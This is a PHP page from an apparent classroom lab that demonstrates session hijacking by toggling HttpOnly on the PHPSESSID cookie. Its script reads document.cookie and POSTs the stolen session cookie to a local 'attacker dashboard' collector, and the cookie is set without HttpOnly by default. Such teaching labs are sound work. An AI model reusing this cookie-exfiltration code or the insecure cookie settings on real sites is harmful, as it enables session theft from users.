<?php
// Handle HttpOnly toggle
if (isset($_GET["httponly"])) {
    $isHttpOnly = ($_GET["httponly"] === "1");
    setcookie("lab_httponly_pref", $isHttpOnly ? "1" : "0", time() + 3600, "/");
    $_COOKIE["lab_httponly_pref"] = $isHttpOnly ? "1" : "0";
}

$currentHttpOnly = isset($_COOKIE["lab_httponly_pref"]) ? ($_COOKIE["lab_httponly_pref"] === "1") : false;

// Configure session parameters before session_start
session_set_cookie_params([
    "lifetime" => 0,
    "path" => "/",
    "secure" => false,
    "httponly" => $currentHttpOnly,
    "samesite" => "Lax"
]);

session_start();

// Force the browser to update the PHPSESSID cookie attributes immediately
setcookie(session_name(), session_id(), [
    "path" => "/",
    "httponly" => $currentHttpOnly,
    "samesite" => "Lax"
]);

$currentSessId = session_id();
$user = $_SESSION["user"] ?? "etudiant";
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>Session Hijacking - Stealing PHPSESSID</title>
    <style>
        body {
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
            background: #f1f5f9;
            color: #0f172a;
            padding: 2rem 1rem;
            margin: 0;
        }
        .box {
            max-width: 620px;
            margin: 0 auto;
            background: #ffffff;
            border-radius: 8px;
            border: 1px solid #cbd5e1;
            padding: 1.5rem;
            box-shadow: 0 4px 6px -1px rgba(0, 0, 0, 0.05);
        }
        h2 { margin-top: 0; margin-bottom: 0.5rem; }
        p { color: #475569; font-size: 0.95rem; }

        .session-info {
            background: #f8fafc;
            border: 1px solid #e2e8f0;
            border-radius: 6px;
            padding: 0.85rem 1rem;
            margin: 1rem 0;
            font-size: 0.9rem;
        }
        .session-info div { margin-bottom: 0.4rem; }
        .session-info div:last-child { margin-bottom: 0; }

        code {
            background: #e2e8f0;
            padding: 0.15rem 0.4rem;
            border-radius: 4px;
            font-family: monospace;
            font-size: 0.88rem;
            color: #0f172a;
        }

        .toggle-group {
            display: flex;
            gap: 0.5rem;
            margin: 1rem 0;
        }
        .toggle-btn {
            flex: 1;
            padding: 0.6rem;
            border-radius: 6px;
            text-align: center;
            text-decoration: none;
            font-size: 0.85rem;
            font-weight: 600;
            border: 1px solid #cbd5e1;
            background: #f8fafc;
            color: #475569;
        }
        .toggle-btn.active-danger {
            background: #fee2e2;
            border-color: #ef4444;
            color: #b91c1c;
        }
        .toggle-btn.active-success {
            background: #dcfce7;
            border-color: #22c55e;
            color: #15803d;
        }

        .js-check-box {
            padding: 0.85rem;
            border-radius: 6px;
            margin: 1rem 0;
            font-size: 0.85rem;
            font-family: monospace;
        }
        .js-check-box.vulnerable {
            background: #fef2f2;
            border: 1px solid #f87171;
            color: #991b1b;
        }
        .js-check-box.protected {
            background: #f0fdf4;
            border: 1px solid #4ade80;
            color: #166534;
        }

        .btn-attack {
            display: block;
            width: 100%;
            box-sizing: border-box;
            background: #dc2626;
            color: #ffffff;
            border: none;
            padding: 0.85rem 1rem;
            border-radius: 6px;
            font-size: 1rem;
            font-weight: 700;
            cursor: pointer;
            text-align: center;
            margin-top: 1rem;
        }
        .btn-attack:hover { background: #b91c1c; }

        .result-box {
            background: #0f172a;
            color: #38bdf8;
            font-family: monospace;
            padding: 1rem;
            border-radius: 6px;
            font-size: 0.85rem;
            min-height: 55px;
            margin-top: 1rem;
            white-space: pre-wrap;
            word-break: break-all;
        }

        .footer-link {
            display: block;
            margin-top: 1.5rem;
            text-align: center;
            font-size: 0.9rem;
            color: #2563eb;
            font-weight: 600;
            text-decoration: none;
        }
        .footer-link:hover { text-decoration: underline; }
    </style>
</head>
<body>

<div class="box">
    <h2>Stealing PHPSESSID Simulation</h2>
    <p>Test how <strong><code>HttpOnly</code></strong> prevents malicious JavaScript from reading and sending <strong><code>PHPSESSID</code></strong>.</p>

    <!-- Session Status -->
    <div class="session-info">
        <div><strong>Logged User:</strong> <?= htmlspecialchars($user) ?></div>
        <div><strong>Session Name:</strong> <code>PHPSESSID</code></div>
        <div><strong>Server Session ID:</strong> <code><?= htmlspecialchars($currentSessId) ?></code></div>
        <div>
            <strong>Server Setting:</strong>
            <?php if ($currentHttpOnly): ?>
                <span style="color: #16a34a; font-weight: bold;">HttpOnly = ON</span>
            <?php else: ?>
                <span style="color: #dc2626; font-weight: bold;">HttpOnly = OFF</span>
            <?php endif; ?>
        </div>
    </div>

    <!-- Toggle Buttons -->
    <label style="font-size: 0.85rem; font-weight: 600; color: #475569;">1. Set HttpOnly Mode:</label>
    <div class="toggle-group">
        <a href="?httponly=0" class="toggle-btn <?= !$currentHttpOnly ? 'active-danger' : '' ?>">
            HttpOnly = OFF (Vulnerable)
        </a>
        <a href="?httponly=1" class="toggle-btn <?= $currentHttpOnly ? 'active-success' : '' ?>">
            HttpOnly = ON (Protected)
        </a>
    </div>

    <!-- Live Browser JS Inspection -->
    <label style="font-size: 0.85rem; font-weight: 600; color: #475569;">2. Live Browser Inspection (document.cookie):</label>
    <div class="js-check-box" id="jsCheckBox">
        Checking document.cookie...
    </div>

    <!-- Attack Button -->
    <label style="font-size: 0.85rem; font-weight: 600; color: #475569;">3. Run Malicious XSS Payload:</label>
    <button class="btn-attack" onclick="runAttackPayload()">
        Run XSS: Steal and Exfiltrate Cookie
    </button>

    <!-- Result Box -->
    <div class="result-box" id="resultBox">Click the button above to execute the simulation.</div>

    <a href="http://localhost:8000" class="footer-link" target="_blank">
        Open Attacker Dashboard (Port 8000) &rarr;
    </a>
</div>

<?php include('footer.php'); ?>

<script>
const collectorUrl = `http://${window.location.hostname || 'localhost'}:8888`;

// Check what JavaScript can actually see right now
function checkLiveCookies() {
    const box = document.getElementById("jsCheckBox");
    const cookies = document.cookie;

    if (cookies.includes("PHPSESSID")) {
        box.className = "js-check-box vulnerable";
        box.innerHTML = `<strong>VULNERABLE:</strong> JavaScript CAN read <code>PHPSESSID</code>!<br><code>document.cookie = "${cookies}"</code>`;
    } else {
        box.className = "js-check-box protected";
        box.innerHTML = `<strong>PROTECTED:</strong> JavaScript CANNOT read <code>PHPSESSID</code>! (HttpOnly is blocking it)<br><code>document.cookie = "${cookies || '(empty)'}"</code>`;
    }
}

// Execute the XSS attack payload
async function runAttackPayload() {
    const res = document.getElementById('resultBox');
    res.textContent = "Executing malicious script: document.cookie...\n";

    const stolenCookies = document.cookie;

    // Check if PHPSESSID is accessible
    if (stolenCookies.includes("PHPSESSID")) {
        // Attack succeeded: Cookie was stolen and sent to collector
        res.textContent += `[!] SUCCESS: JavaScript accessed PHPSESSID!\n`;
        res.textContent += `Stolen payload: ${stolenCookies}\n`;
        res.textContent += `Sending stolen cookie to Attacker Dashboard (${collectorUrl})...\n`;

        try {
            await fetch(`${collectorUrl}/collect`, {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify({
                    username: "<?= htmlspecialchars($user) ?>",
                    synthetic_token: stolenCookies,
                    cookie: stolenCookies,
                    is_accessible_to_js: 1,
                    is_httponly_blocked: 0,
                    interaction_type: "PHPSESSID Stolen"
                })
            });
            res.textContent += `[✔ SENT] PHPSESSID sent to Attacker Dashboard! Check Port 8000.`;
        } catch (e) {
            res.textContent += `[!] Error contacting collector on port 8888.`;
        }
    } else {
        // Attack failed: HttpOnly completely prevented JavaScript from getting the cookie!
        res.textContent += `[BLOCKED] NO COOKIE SENT TO ATTACKER!\n`;
        res.textContent += `Reason: PHPSESSID has HttpOnly enabled.\n`;
        res.textContent += `document.cookie returned: "${stolenCookies || '(empty)'}"\n`;
        res.textContent += `The malicious script got NOTHING. Attack thwarted by HttpOnly!`;
    }
}

// Run check on load
checkLiveCookies();
</script>
</body>
</html>
